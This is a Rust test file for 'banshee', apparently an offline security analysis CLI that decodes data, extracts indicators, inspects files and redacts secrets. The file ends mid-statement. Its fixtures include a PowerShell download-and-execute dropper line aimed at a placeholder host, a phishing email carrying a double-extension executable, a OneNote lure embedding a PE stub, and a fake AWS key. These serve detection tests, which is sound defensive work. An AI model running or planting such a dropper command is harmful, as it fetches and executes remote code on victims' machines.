use assert_cmd::Command;
use base64::Engine as _;
use base64::engine::general_purpose::STANDARD;
use flate2::Compression;
use flate2::write::GzEncoder;
use jsonwebtoken::{Algorithm, EncodingKey, Header, encode};
use predicates::prelude::*;
use rcgen::{
    BasicConstraints, CertificateParams, CertifiedIssuer, DistinguishedName, DnType,
    ExtendedKeyUsagePurpose, IsCa, KeyPair, KeyUsagePurpose,
};
use serde_json::json;
use std::io::Write;
use std::path::PathBuf;

#[test]
fn whatis_accepts_positional_input() {
    let mut command = Command::cargo_bin("banshee").expect("binary");
    command
        .args(["whatis", "aGVsbG8lMjB3b3JsZA=="])
        .assert()
        .success()
        .stdout(predicate::str::contains("Base64"))
        .stdout(predicate::str::contains("URL encoding"))
        .stdout(predicate::str::contains("hello world"));
}

#[test]
fn banner_prints_wordmark_and_mask_silhouette() {
    let mut command = Command::cargo_bin("banshee").expect("binary");
    command
        .arg("banner")
        .assert()
        .success()
        .stdout(predicate::str::contains("|____/"))
        .stdout(predicate::str::contains("⣿"))
        .stdout(predicate::str::contains("OFFLINE SECURITY"));

    let mut compact = Command::cargo_bin("banshee").expect("binary");
    compact
        .args(["banner", "--compact"])
        .assert()
        .success()
        .stdout(predicate::str::contains("|____/"))
        .stdout(predicate::str::contains("⣿").not());
}

#[test]
fn dotnet_metadata_of_a_framework_assembly() {
    // Uses the .NET Framework installed on Windows; skipped elsewhere.
    let path = std::path::Path::new(r"C:\Windows\Microsoft.NET\Framework64\v4.0.30319\System.dll");
    if !path.exists() {
        return;
    }
    let mut command = Command::cargo_bin("banshee").expect("binary");
    command
        .args(["file", "inspect"])
        .arg(path)
        .assert()
        .success()
        .stdout(predicate::str::contains("Format: PE executable (.NET)"))
        .stdout(predicate::str::contains(".NET assembly: System 4.0.0.0"))
        .stdout(predicate::str::contains("mscorlib 4.0.0.0"))
        .stdout(predicate::str::contains("kernel32.dll!"));
}

#[test]
fn email_messages_list_attachments_and_mismatches() {
    let path = temp_fixture("message.eml");
    std::fs::write(
        &path,
        "From: Support <help@bank.test>\r\nReply-To: pay@collector.test\r\nSubject: Invoice\r\n\
Date: Mon, 12 Oct 2026 10:00:00 +0000\r\nMessage-ID: <1@bank.test>\r\nMIME-Version: 1.0\r\n\
Content-Type: multipart/mixed; boundary=\"b\"\r\n\r\n--b\r\nContent-Type: text/plain\r\n\r\n\
Open http://pay.collector.test/i\r\n--b\r\nContent-Type: application/x-msdownload\r\n\
Content-Disposition: attachment; filename=\"scan.pdf.exe\"\r\nContent-Transfer-Encoding: base64\r\n\r\n\
TVqQAA==\r\n--b--\r\n",
    )
    .expect("write message");
    let mut command = Command::cargo_bin("banshee").expect("binary");
    command
        .args(["file", "inspect"])
        .arg(&path)
        .assert()
        .success()
        .stdout(predicate::str::contains("Format: Email message"))
        .stdout(predicate::str::contains(
            "scan.pdf.exe (application/x-msdownload, 4 bytes",
        ))
        .stdout(predicate::str::contains("double extension"))
        .stdout(predicate::str::contains(
            "reply-to domain (collector.test) differs",
        ))
        .stdout(predicate::str::contains("http://pay.collector.test/i"));
    std::fs::remove_file(path).expect("remove message");
}

#[test]
fn script_files_report_high_signal_behaviors() {
    let path = temp_fixture("dropper.ps1");
    std::fs::write(
        &path,
        "IEX (New-Object Net.WebClient).DownloadString('http://x.example.test/a.ps1')\n",
    )
    .expect("write script");
    let mut command = Command::cargo_bin("banshee").expect("binary");
    command
        .args(["file", "inspect"])
        .arg(&path)
        .assert()
        .success()
        .stdout(predicate::str::contains("Format: PowerShell script"))
        .stdout(predicate::str::contains(
            "downloads content and executes it in memory",
        ));
    std::fs::remove_file(path).expect("remove script");
}

#[test]
fn console_history_saves_and_replays_a_session() {
    let script = temp_fixture("session.txt");
    let _ = std::fs::remove_file(&script);
    let script_path = script.display().to_string();
    let mut record = Command::cargo_bin("banshee").expect("binary");
    record
        .arg("shell")
        .write_stdin(format!(
            "decode base64 aGVsbG8=\nhistory\n!1\n!7\nsave {script_path}\nsave {script_path}\nexit\n"
        ))
        .assert()
        .success()
        .stdout(predicate::str::contains("   1  decode base64 aGVsbG8="))
        .stdout(predicate::str::contains("Saved 2 command(s)"))
        .stderr(predicate::str::contains("no such history entry"))
        .stderr(predicate::str::contains("add --force"));
    assert_eq!(
        std::fs::read_to_string(&script).expect("saved script"),
        "decode base64 aGVsbG8=\ndecode base64 aGVsbG8=\n"
    );

    let mut replay = Command::cargo_bin("banshee").expect("binary");
    replay
        .arg("shell")
        .write_stdin(format!("run {script_path}\nexit\n"))
        .assert()
        .success()
        .stdout(predicate::str::contains(
            "banshee> decode base64 aGVsbG8=\nhello\n",
        ));
    std::fs::remove_file(script).expect("remove script");
}

#[test]
fn hexdump_shows_a_bounded_window() {
    let mut command = Command::cargo_bin("banshee").expect("binary");
    command
        .args(["hexdump", "--offset", "0x2", "-n", "5", "--width", "8"])
        .arg("ABCDEFGHIJ")
        .assert()
        .success()
        .stdout("00000002  43 44 45 46  47           |CDEFG|\n00000007\n");
}

#[test]
fn strings_lists_ascii_and_utf16_with_offsets() {
    let path = temp_fixture("strings.bin");
    let mut data = b"\x00\x01http://evil.example.test/a\x00\xff".to_vec();
    data.extend("WideName".encode_utf16().flat_map(u16::to_le_bytes));
    std::fs::write(&path, &data).expect("write fixture");

    let mut text = Command::cargo_bin("banshee").expect("binary");
    text.args(["strings", "--file"])
        .arg(&path)
        .assert()
        .success()
        .stdout(predicate::str::contains(
            "0x00000002  ascii    http://evil.example.test/a",
        ))
        .stdout(predicate::str::contains("utf16le  WideName"));

    let mut plain = Command::cargo_bin("banshee").expect("binary");
    plain
        .args(["strings", "--plain", "--encoding", "utf16le", "--file"])
        .arg(&path)
        .assert()
        .success()
        .stdout("WideName\n");

    let mut bounded = Command::cargo_bin("banshee").expect("binary");
    bounded
        .args(["strings", "--max-strings", "1", "--file"])
        .arg(&path)
        .assert()
        .success()
        .stderr(predicate::str::contains("listed 1 of 2 strings"));
    std::fs::remove_file(path).expect("remove fixture");
}

#[test]
fn lang_tr_translates_labels_but_not_machine_readable_output() {
    let mut turkish = Command::cargo_bin("banshee").expect("binary");
    turkish
        .args(["--lang", "tr", "whatis", "aGVsbG8="])
        .assert()
        .success()
        .stdout(predicate::str::contains("Nihai sonuç:"))
        .stdout(predicate::str::contains("Katmanlar:"));

    let mut json = Command::cargo_bin("banshee").expect("binary");
    json.args(["--lang", "tr", "whatis", "--json", "aGVsbG8="])
        .assert()
        .success()
        .stdout(predicate::str::contains("\"final_value\""))
        .stdout(predicate::str::contains("Nihai").not());

    let mut help = Command::cargo_bin("banshee").expect("binary");
    help.args(["--lang", "tr", "--help"])
        .assert()
        .success()
        .stdout(predicate::str::contains("ANALİZ"))
        .stdout(predicate::str::contains("HIZLI BAŞLANGIÇ"));

    let mut env = Command::cargo_bin("banshee").expect("binary");
    env.env("BANSHEE_LANG", "tr")
        .args(["hash", "identify", "d41d8cd98f00b204e9800998ecf8427e"])
        .assert()
        .success()
        .stdout(predicate::str::contains("Uzunluk: 128 bit"));

    let mut invalid = Command::cargo_bin("banshee").expect("binary");
    invalid
        .args(["--lang", "xx", "whatis", "a"])
        .assert()
        .code(2);
}

#[test]
fn output_writes_to_a_new_file_and_keeps_stdout_clean() {
    let path = temp_fixture("output.txt");
    let mut command = Command::cargo_bin("banshee").expect("binary");
    command
        .args(["encode", "base64", "hello", "--output"])
        .arg(&path)
        .assert()
        .success()
        .stdout("");
    assert_eq!(
        std::fs::read_to_string(&path).expect("read output"),
        "aGVsbG8=\n"
    );
    std::fs::remove_file(path).expect("remove output");
}

#[test]
fn output_requires_force_before_overwriting() {
    let path = temp_fixture("existing-output.txt");
    std::fs::write(&path, b"keep me").expect("write existing output");

    let mut refused = Command::cargo_bin("banshee").expect("binary");
    refused
        .args(["banner", "--compact", "--output"])
        .arg(&path)
        .assert()
        .code(2)
        .stderr(predicate::str::contains("use --force to overwrite"));
    assert_eq!(
        std::fs::read(&path).expect("read preserved output"),
        b"keep me"
    );

    let mut forced = Command::cargo_bin("banshee").expect("binary");
    forced
        .args(["banner", "--compact", "--output"])
        .arg(&path)
        .arg("--force")
        .assert()
        .success()
        .stdout("");
    assert!(
        std::fs::read_to_string(&path)
            .expect("read replaced output")
            .contains("|____/")
    );
    std::fs::remove_file(path).expect("remove output");
}

#[test]
fn processing_error_does_not_create_pending_output_file() {
    let path = temp_fixture("failed-output.txt");
    let mut command = Command::cargo_bin("banshee").expect("binary");
    command
        .args(["decode", "base64", "not valid!", "--output"])
        .arg(&path)
        .assert()
        .code(2)
        .stderr(predicate::str::contains("invalid Base64"));
    assert!(!path.exists());
}

#[test]
fn quiet_supports_exit_status_only_scans() {
    let mut command = Command::cargo_bin("banshee").expect("binary");
    command
        .args(["extract", "--quiet", "--fail-on-findings", "8.8.8.8"])
        .assert()
        .code(1)
        .stdout("")
        .stderr("");
}

#[test]
fn verbose_uses_stderr_without_leaking_input() {
    let secret_value = "do-not-repeat-this-value";
    let mut command = Command::cargo_bin("banshee").expect("binary");
    command
        .args(["encode", "base64", "--verbose", secret_value])
        .assert()
        .success()
        .stdout(predicate::str::contains("ZG8tbm90LXJlcGVhdC10aGlzLXZhbHVl"))
        .stderr(predicate::str::contains(
            "[banshee] offline mode; output=stdout",
        ))
        .stderr(predicate::str::contains("[banshee] completed in"))
        .stderr(predicate::str::contains(secret_value).not());
}

#[test]
fn whatis_accepts_stdin_and_json_output() {
    let mut command = Command::cargo_bin("banshee").expect("binary");
    command
        .args(["whatis", "--json"])
        .write_stdin("Njg2NTZjNmM2Zg==\n")
        .assert()
        .success()
        .stdout(predicate::str::contains("\"final_value\": \"hello\""));
}

#[test]
fn entropy_reports_encoded_values() {
    let mut command = Command::cargo_bin("banshee").expect("binary");
    command
        .args(["entropy", "aGVsbG8gd29ybGQ="])
        .assert()
        .success()
        .stdout(predicate::str::contains("Classification: encoded data"));
}

#[test]
fn jwt_inspect_decodes_a_token() {
    let token = "eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjMifQ.signature";
    let mut command = Command::cargo_bin("banshee").expect("binary");
    command
        .args(["jwt", "inspect", token])
        .assert()
        .success()
        .stdout(predicate::str::contains("HS256"))
        .stdout(predicate::str::contains("Signature was not verified"));
}

#[test]
fn extract_normalizes_defanged_iocs_from_stdin() {
    let mut command = Command::cargo_bin("banshee").expect("binary");
    command
        .args(["extract", "--defang"])
        .write_stdin("hxxps[://]EVIL[.]example[.]com/a source=8[.]8[.]8[.]8\n")
        .assert()
        .success()
        .stdout(predicate::str::contains(
            "url\thxxps://evil[.]example[.]com/a",
        ))
        .stdout(predicate::str::contains("ipv4\t8[.]8[.]8[.]8"));
}

#[test]
fn extract_filters_to_hashes() {
    let mut command = Command::cargo_bin("banshee").expect("binary");
    command
        .args([
            "extract",
            "--hash",
            "8.8.8.8 d41d8cd98f00b204e9800998ecf8427e example.com",
        ])
        .assert()
        .success()
        .stdout(predicate::str::contains(
            "hash\td41d8cd98f00b204e9800998ecf8427e",
        ))
        .stdout(predicate::str::contains("ipv4").not());
}

#[test]
fn extract_supports_csv_and_jsonl_output() {
    let mut csv = Command::cargo_bin("banshee").expect("binary");
    csv.args(["extract", "--format", "csv", "8.8.8.8 example.com"])
        .assert()
        .success()
        .stdout(predicate::str::contains("kind,value,detail"))
        .stdout(predicate::str::contains("ipv4,8.8.8.8,"));

    let mut jsonl = Command::cargo_bin("banshee").expect("binary");
    jsonl
        .args(["extract", "--format", "jsonl", "8.8.8.8"])
        .assert()
        .success()
        .stdout(predicate::str::starts_with("{\"kind\":\"ipv4\""));
}

#[test]
fn extract_summarizes_counts_and_applies_local_lists() {
    let allowlist = temp_fixture("ioc-allowlist.txt");
    let denylist = temp_fixture("ioc-denylist.txt");
    std::fs::write(&allowlist, b"# known safe\nsafe.*\n").expect("write allowlist");
    std::fs::write(&denylist, b"8.8.8.8\n*.example.com\n").expect("write denylist");

    let mut command = Command::cargo_bin("banshee").expect("binary");
    command
        .args(["extract", "--summary", "--sort", "count", "--allowlist"])
        .arg(&allowlist)
        .arg("--denylist")
        .arg(&denylist)
        .arg("8.8.8.8 safe.example.com evil.example.com 8.8.8.8")
        .assert()
        .success()
        .stdout(predicate::str::contains(
            "Summary: 2 unique IOC(s), 3 occurrence(s)",
        ))
        .stdout(predicate::str::contains(
            "ipv4\t8.8.8.8\tcount=2\tlines=1-1",
        ))
        .stdout(predicate::str::contains("evil.example.com"))
        .stdout(predicate::str::contains("safe.example.com").not());

    std::fs::remove_file(allowlist).expect("remove allowlist");
    std::fs::remove_file(denylist).expect("remove denylist");
}

#[test]
fn color_policy_is_explicit_and_never_leaks_into_structured_output() {
    let mut colored = Command::cargo_bin("banshee").expect("binary");
    colored
        .args(["extract", "--color", "always", "8.8.8.8"])
        .assert()
        .success()
        .stdout(predicate::str::contains("\x1b[34mipv4\x1b[0m"));

    let mut disabled = Command::cargo_bin("banshee").expect("binary");
    disabled
        .args(["--no-color", "extract", "8.8.8.8"])
        .assert()
        .success()
        .stdout(predicate::str::contains("\x1b[").not())
        .stdout(predicate::str::contains("ipv4\t8.8.8.8"));

    let mut json = Command::cargo_bin("banshee").expect("binary");
    json.args(["extract", "--color", "always", "--json", "8.8.8.8"])
        .assert()
        .success()
        .stdout(predicate::str::contains("\x1b[").not())
        .stdout(predicate::str::contains("\"kind\": \"ipv4\""));
}

#[test]
fn fail_on_findings_uses_distinct_exit_statuses() {
    let mut suspicious = Command::cargo_bin("banshee").expect("binary");
    suspicious
        .args(["extract", "--fail-on-findings", "8.8.8.8"])
        .assert()
        .code(1)
        .stdout(predicate::str::contains("ipv4\t8.8.8.8"));

    let mut clean = Command::cargo_bin("banshee").expect("binary");
    clean
        .args(["extract", "--fail-on-findings", "ordinary-text"])
        .assert()
        .success();

    let mut invalid = Command::cargo_bin("banshee").expect("binary");
    invalid
        .args(["decode", "base64", "not valid base64!"])
        .assert()
        .code(2)
        .stderr(predicate::str::contains("invalid Base64"));
}

#[test]
fn hash_calculate_outputs_known_digest() {
    let mut command = Command::cargo_bin("banshee").expect("binary");
    command
        .args(["hash", "calculate", "--algorithm", "sha256", "hello"])
        .assert()
        .success()
        .stdout(predicate::str::contains(
            "2cf24dba5fb0a30e26e83b2ac5b9e29e1b161e5c1fa7425e73043362938b9824",
        ));
}

#[test]
fn hash_identify_recognizes_sha1() {
    let mut command = Command::cargo_bin("banshee").expect("binary");
    command
        .args([
            "hash",
            "identify",
            "a9993e364706816aba3e25717850c26c9cd0d89d",
        ])
        .assert()
        .success()
        .stdout(predicate::str::contains("SHA-1"));
}

#[test]
fn timestamp_converts_in_both_directions() {
    let mut to_human = Command::cargo_bin("banshee").expect("binary");
    to_human
        .args(["timestamp", "to-human", "1704067200"])
        .assert()
        .success()
        .stdout(predicate::str::contains("2024-01-01T00:00:00Z"));

    let mut to_unix = Command::cargo_bin("banshee").expect("binary");
    to_unix
        .args(["timestamp", "to-unix", "2024-01-01T00:00:00Z"])
        .assert()
        .success()
        .stdout(predicate::str::contains("1704067200"));
}

#[test]
fn regex_test_reports_matches() {
    let mut command = Command::cargo_bin("banshee").expect("binary");
    command
        .args(["regex", "test", r"user=(\w+)", "user=alice user=bob"])
        .assert()
        .success()
        .stdout(predicate::str::contains("Matches: 2"))
        .stdout(predicate::str::contains("user=alice"));
}

#[test]
fn analyze_scans_multiple_tokens_from_stdin() {
    let mut command = Command::cargo_bin("banshee").expect("binary");
    command
        .arg("analyze")
        .write_stdin("aGVsbG8= 68656c6c6f 8.8.8.8\n")
        .assert()
        .success()
        .stdout(predicate::str::contains("Interesting tokens: 3"))
        .stdout(predicate::str::contains("IOCs: 1"));
}

#[test]
fn analyze_supports_csv_and_jsonl_output() {
    let mut csv = Command::cargo_bin("banshee").expect("binary");
    csv.args(["analyze", "--format", "csv", "aGVsbG8= 8.8.8.8"])
        .assert()
        .success()
        .stdout(predicate::str::contains(
            "record_type,line,kind,value,detail",
        ))
        .stdout(predicate::str::contains("analysis,1,Base64,hello,aGVsbG8="));

    let mut jsonl = Command::cargo_bin("banshee").expect("binary");
    jsonl
        .args(["analyze", "--format", "jsonl", "aGVsbG8="])
        .assert()
        .success()
        .stdout(predicate::str::starts_with(
            "{\"line\":1,\"token\":\"aGVsbG8=\"",
        ));
}

#[test]
fn encode_and_decode_unicode() {
    let mut encode = Command::cargo_bin("banshee").expect("binary");
    encode
        .args(["encode", "unicode", "Banshee 👻"])
        .assert()
        .success()
        .stdout(predicate::str::contains(r"\uD83D\uDC7B"));

    let mut decode = Command::cargo_bin("banshee").expect("binary");
    decode
        .args(["decode", "unicode", r"Banshee \uD83D\uDC7B"])
        .assert()
        .success()
        .stdout(predicate::str::contains("Banshee 👻"));
}

#[test]
fn recipe_applies_nested_text_and_compression_layers() {
    let mut encoder = GzEncoder::new(Vec::new(), Compression::default());
    encoder
        .write_all(b"hello%20world")
        .expect("compress fixture");
    let encoded = STANDARD.encode(encoder.finish().expect("finish gzip"));

    let mut command = Command::cargo_bin("banshee").expect("binary");
    command
        .args(["recipe", "base64|gzip|url", &encoded])
        .assert()
        .success()
        .stdout(predicate::str::contains("[1] decode:base64"))
        .stdout(predicate::str::contains("[2] decode:gzip"))
        .stdout(predicate::str::contains("[3] decode:url"))
        .stdout(predicate::str::contains("hello world"));
}

#[test]
fn recipe_json_preserves_binary_final_data_as_base64() {
    let mut command = Command::cargo_bin("banshee").expect("binary");
    command
        .args(["recipe", "encode:gzip", "--json", "hello"])
        .assert()
        .success()
        .stdout(predicate::str::contains("\"final_bytes\":"))
        .stdout(predicate::str::contains("\"final_base64\":"))
        .stdout(predicate::str::contains("\"operation\": \"encode:gzip\""));
}

#[test]
fn watch_once_analyzes_existing_log_content() {
    let path = temp_fixture("watch.log");
    std::fs::write(&path, b"aGVsbG8= source=8.8.8.8\n").expect("write fixture");

    let mut command = Command::cargo_bin("banshee").expect("binary");
    command
        .args(["watch", "--once"])
        .arg(&path)
        .assert()
        .success()
        .stdout(predicate::str::contains("Watch: 24 bytes analyzed"))
        .stdout(predicate::str::contains("ipv4\t8.8.8.8"))
        .stdout(predicate::str::contains("line 1\thello"));

    std::fs::remove_file(path).expect("remove fixture");
}

#[test]
fn watch_supports_jsonl_output() {
    let path = temp_fixture("watch-jsonl.log");
    std::fs::write(&path, b"source=8.8.8.8\n").expect("write fixture");

    let mut command = Command::cargo_bin("banshee").expect("binary");
    command
        .args(["watch", "--once", "--format", "jsonl"])
        .arg(&path)
        .assert()
        .success()
        .stdout(predicate::str::starts_with("{\"path\":"));

    std::fs::remove_file(path).expect("remove fixture");
}

#[test]
fn jwt_verify_checks_signature_and_claims() {
    let token = encode(
        &Header::new(Algorithm::HS256),
        &json!({"aud": "banshee", "iss": "local"}),
        &EncodingKey::from_secret(b"test-secret"),
    )
    .expect("encode token");
    let mut command = Command::cargo_bin("banshee").expect("binary");
    command
        .args([
            "jwt",
            "verify",
            "--algorithm",
            "hs256",
            "--secret",
            "test-secret",
            "--audience",
            "banshee",
            "--issuer",
            "local",
            &token,
        ])
        .assert()
        .success()
        .stdout(predicate::str::contains("Verified: yes"))
        .stdout(predicate::str::contains("Audience validated: true"));
}

#[test]
fn whatis_decodes_base64_wrapped_gzip() {
    let mut encoder = GzEncoder::new(Vec::new(), Compression::default());
    encoder.write_all(b"compressed banshee").expect("compress");
    let encoded = STANDARD.encode(encoder.finish().expect("finish gzip"));

    let mut command = Command::cargo_bin("banshee").expect("binary");
    command
        .args(["whatis", &encoded])
        .assert()
        .success()
        .stdout(predicate::str::contains("Base64"))
        .stdout(predicate::str::contains("Gzip"))
        .stdout(predicate::str::contains("compressed banshee"));
}

#[test]
fn extract_normalizes_email_and_mac() {
    let mut command = Command::cargo_bin("banshee").expect("binary");
    command
        .args([
            "extract",
            "--email",
            "--mac",
            "SOC[@]Example[.]COM AA-BB-CC-DD-EE-FF",
        ])
        .assert()
        .success()
        .stdout(predicate::str::contains("email\tsoc@example.com"))
        .stdout(predicate::str::contains("mac\taa:bb:cc:dd:ee:ff"));
}

#[test]
fn extract_redacts_secret_candidates_and_context_by_default() {
    let secret = "AKIA1234567890ABCDEF";
    let input = format!("before\napi_key={secret}\nafter");

    let mut command = Command::cargo_bin("banshee").expect("binary");
    command
        .args(["extract", "--secret", "--context", "1", "--json", &input])
        .assert()
        .success()
        .stdout(predicate::str::contains(secret).not())
        .stdout(predicate::str::contains("AKIA…CDEF [REDACTED]"))
        .stdout(predicate::str::contains("\"source\": \"argument\""))
        .stdout(predicate::str::contains("\"line\": 2"))
        .stdout(predicate::str::contains("\"column\": 9"));

    let mut verbose = Command::cargo_bin("banshee").expect("binary");
    verbose
        .args(["extract", "--secret", "--verbose", &input])
        .assert()
        .success()
        .stdout(predicate::str::contains(secret).not())
        .stderr(predicate::str::contains(secret).not());
}

#[test]
fn extract_reveals_secret_candidates_only_with_explicit_opt_in() {
    let secret = "AKIA1234567890ABCDEF";
    let input = format!("api_key={secret}");
    let mut command = Command::cargo_bin("banshee").expect("binary");
    command
        .args(["extract", "--secret", "--reveal-secrets", "--json", &input])
        .assert()
        .success()
        .stdout(predicate::str::contains(secret))
        .stdout(predicate::str::contains("\"redacted\": false"));
}

#[test]
fn binary_analysis_omits_positions_and_rule_samples_redact_secrets() {
    let secret = "AKIA1234567890ABCDEF";
    let sample = temp_fixture("binary-secret.bin");
    let rules = temp_fixture("secret-preview-rules.toml");
    let mut bytes = vec![0xff, 0x00];
    bytes.extend_from_slice(format!("api_key={secret}").as_bytes());
    std::fs::write(&sample, bytes).expect("write binary secret fixture");
    std::fs::write(
        &rules,
        format!(
            r#"
version = 1
[[rules]]
id = "secret-preview"
kind = "literal"
pattern = "{secret}"
"#
        ),
    )
    .expect("write secret rule fixture");

    let mut analyze = Command::cargo_bin("banshee").expect("binary");
    analyze
        .args(["analyze", "--format", "json", "--file"])
        .arg(&sample)
        .assert()
        .success()
        .stdout(predicate::str::contains(secret).not())
        .stdout(predicate::str::contains("\"positions_available\": false"))
        .stdout(predicate::str::contains("\"first_line\": null"));

    let mut report = Command::cargo_bin("banshee").expect("binary");
    report
        .arg("report")
        .arg(&sample)
        .args(["--format", "json"])
        .assert()
        .success()
        .stdout(predicate::str::contains(secret).not())
        .stdout(predicate::str::contains("[REDACTED]"));

    let mut directory_scan = Command::cargo_bin("banshee").expect("binary");
    directory_scan
        .arg("scan")
        .arg(&sample)
        .args(["--format", "json"])
        .assert()
        .success()
        .stdout(predicate::str::contains(secret).not())
        .stdout(predicate::str::contains("[REDACTED]"));

    let mut rule_scan = Command::cargo_bin("banshee").expect("binary");
    rule_scan
        .args(["rules", "scan", "--rules"])
        .arg(&rules)
        .arg("--file")
        .arg(&sample)
        .assert()
        .success()
        .stdout(predicate::str::contains(secret).not())
        .stdout(predicate::str::contains("********************"));

    std::fs::remove_file(sample).expect("remove binary fixture");
    std::fs::remove_file(rules).expect("remove rules fixture");
}

fn temp_fixture(name: &str) -> PathBuf {
    std::env::temp_dir().join(format!("banshee-{}-{name}", std::process::id()))
}

#[test]
fn encode_reads_binary_files_without_utf8_conversion() {
    let path = temp_fixture("binary.dat");
    std::fs::write(&path, [0_u8, 255]).expect("write fixture");

    let mut command = Command::cargo_bin("banshee").expect("binary");
    command
        .args(["encode", "base64", "--file"])
        .arg(&path)
        .assert()
        .success()
        .stdout("AP8=\n");

    std::fs::remove_file(path).expect("remove fixture");
}

#[test]
fn new_codecs_are_available_from_the_cli() {
    let mut base32 = Command::cargo_bin("banshee").expect("binary");
    base32
        .args(["encode", "base32", "hello"])
        .assert()
        .success()
        .stdout("NBSWY3DP\n");

    let mut punycode = Command::cargo_bin("banshee").expect("binary");
    punycode
        .args(["encode", "punycode", "bücher.de"])
        .assert()
        .success()
        .stdout("xn--bcher-kva.de\n");

    let mut binary = Command::cargo_bin("banshee").expect("binary");
    binary
        .args(["decode", "binary", "01101000 01101001"])
        .assert()
        .success()
        .stdout("hi\n");
}

#[test]
fn file_inspect_recognizes_event_logs_captures_notebooks_and_dumps() {
    let inspect = |name: &str, bytes: Vec<u8>| {
        let path = temp_fixture(name);
        std::fs::write(&path, bytes).expect("write fixture");
        let output = Command::cargo_bin("banshee")
            .expect("binary")
            .args(["file", "inspect"])
            .arg(&path)
            .output()
            .expect("run file inspect");
        std::fs::remove_file(&path).expect("remove fixture");
        assert!(output.status.success(), "{name}");
        String::from_utf8(output.stdout).expect("UTF-8 output")
    };

    // EVTX file header with a valid checksum and no chunks.
    let mut evtx = vec![0_u8; 4096];
    evtx[..8].copy_from_slice(b"ElfFile\0");
    evtx[36..38].copy_from_slice(&2_u16.to_le_bytes());
    evtx[38..40].copy_from_slice(&3_u16.to_le_bytes());
    let mut crc = flate2::Crc::new();
    crc.update(&evtx[..120]);
    evtx[124..128].copy_from_slice(&crc.sum().to_le_bytes());
    let text = inspect("header.evtx", evtx);
    assert!(text.contains("Format: Windows event log (EVTX)"), "{text}");
    assert!(text.contains("Records: 0"), "{text}");
    assert!(!text.contains("Finding:"), "{text}");

    // Classic pcap with one Ethernet/IPv4/UDP DNS query.
    let mut dns = vec![0x12, 0x34, 0x01, 0x00, 0, 1, 0, 0, 0, 0, 0, 0];
    for label in ["update", "example", "net"] {
        dns.push(label.len() as u8);
        dns.extend(label.as_bytes());
    }
    dns.extend([0, 0, 1, 0, 1]);
    let mut udp = 50_000_u16.to_be_bytes().to_vec();
    udp.extend(53_u16.to_be_bytes());
    udp.extend(((8 + dns.len()) as u16).to_be_bytes());
    udp.extend([0, 0]);
    udp.extend(dns);
    let mut ip = vec![0x45, 0];
    ip.extend(((20 + udp.len()) as u16).to_be_bytes());
    ip.extend([0, 0, 0x40, 0, 64, 17, 0, 0, 192, 0, 2, 10, 192, 0, 2, 53]);
    ip.extend(udp);
    let mut frame = vec![2_u8; 12];
    frame.extend([0x08, 0x00]);
    frame.extend(ip);
    let mut pcap = vec![0xD4, 0xC3, 0xB2, 0xA1, 2, 0, 4, 0];
    pcap.extend([0; 8]);
    pcap.extend(65_535_u32.to_le_bytes());
    pcap.extend(1_u32.to_le_bytes());
    pcap.extend(1_700_000_000_u32.to_le_bytes());
    pcap.extend(0_u32.to_le_bytes());
    pcap.extend((frame.len() as u32).to_le_bytes());
    pcap.extend((frame.len() as u32).to_le_bytes());
    pcap.extend(frame);
    let text = inspect("query.pcap", pcap);
    assert!(text.contains("Format: Packet capture (pcap)"), "{text}");
    assert!(
        text.contains("DNS queries: update.example.net x1"),
        "{text}"
    );

    // OneNote section with one embedded PE file.
    let mut one = vec![
        0xE4, 0x52, 0x5C, 0x7B, 0x8C, 0xD8, 0xA7, 0x4D, 0xAE, 0xB1, 0x53, 0x78, 0xD0, 0x29, 0x96,
        0xD3,
    ];
    one.extend([0; 32]);
    one.extend([
        0xE7, 0x16, 0xE3, 0xBD, 0x65, 0x26, 0x11, 0x45, 0xA4, 0xC4, 0x8D, 0x4D, 0x0B, 0x7A, 0x9E,
        0xAC,
    ]);
    one.extend(6_u64.to_le_bytes());
    one.extend([0; 12]);
    one.extend(b"MZ\x90\0\x03\0");
    let text = inspect("lure.one", one);
    assert!(text.contains("Format: OneNote section"), "{text}");
    assert!(
        text.contains("Finding: OneNote notebook embeds a Windows executable (PE)"),
        "{text}"
    );

    // Minidump with one SystemInfo stream.
    let mut dump = b"MDMP".to_vec();
    dump.extend(0xA793_u32.to_le_bytes());
    dump.extend(1_u32.to_le_bytes());
    dump.extend(32_u32.to_le_bytes());
    dump.extend([0; 16]);
    dump.extend(7_u32.to_le_bytes());
    dump.extend(56_u32.to_le_bytes());
    dump.extend(44_u32.to_le_bytes());
    let mut system = vec![9, 0, 6, 0, 0, 0, 8, 1];
    system.extend(10_u32.to_le_bytes());
    system.extend(0_u32.to_le_bytes());
    system.extend(26_200_u32.to_le_bytes());
    system.resize(56, 0);
    dump.extend(system);
    let text = inspect("crash.dmp", dump);
    assert!(text.contains("Format: Windows minidump"), "{text}");
    assert!(text.contains("Windows version: 10.0.26200"), "{text}");
}

#[test]
fn file_inspect_reports_elf_headers() {
    let path = temp_fixture("fixture.elf");
    let mut bytes = vec![0_u8; 0x100];
    bytes[..6].copy_from_slice(b"\x7FELF\x02\x01");
    bytes[16..18].copy_from_slice(&2_u16.to_le_bytes());
    bytes[18..20].copy_from_slice(&0x3E_u16.to_le_bytes());
    bytes[24..32].copy_from_slice(&0x401000_u64.to_le_bytes());
    bytes[32..40].copy_from_slice(&64_u64.to_le_bytes());
    bytes[54..56].copy_from_slice(&56_u16.to_le_bytes());
    bytes[56..58].copy_from_slice(&1_u16.to_le_bytes());
    bytes[60..62].copy_from_slice(&9_u16.to_le_bytes());
    bytes[64..68].copy_from_slice(&3_u32.to_le_bytes());
    bytes[72..80].copy_from_slice(&0x80_u64.to_le_bytes());
    bytes[96..104].copy_from_slice(&28_u64.to_le_bytes());
    bytes[0x80..0x9c].copy_from_slice(b"/lib64/ld-linux-x86-64.so.2\0");
    std::fs::write(&path, bytes).expect("write ELF fixture");

    let mut command = Command::cargo_bin("banshee").expect("binary");
    command
        .args(["file", "inspect"])
        .arg(&path)
        .assert()
        .success()
        .stdout(predicate::str::contains("Format: ELF executable"))
        .stdout(predicate::str::contains("Architecture: x86-64"))
        .stdout(predicate::str::contains("Entry point: 0x401000"))
        .stdout(predicate::str::contains(
            "ELF interpreter: /lib64/ld-linux-x86-64.so.2",
        ));

    std::fs::remove_file(path).expect("remove fixture");
}

#[test]
fn builtin_rules_are_listed_printed_and_applied() {
    let mut list = Command::cargo_bin("banshee").expect("binary");
    list.args(["rules", "builtin", "--list"])
        .assert()
        .success()
        .stdout(predicate::str::contains("Built-in rules: "))
        .stdout(predicate::str::contains("builtin.lolbin.certutil-decode"));

    let mut print = Command::cargo_bin("banshee").expect("binary");
    print
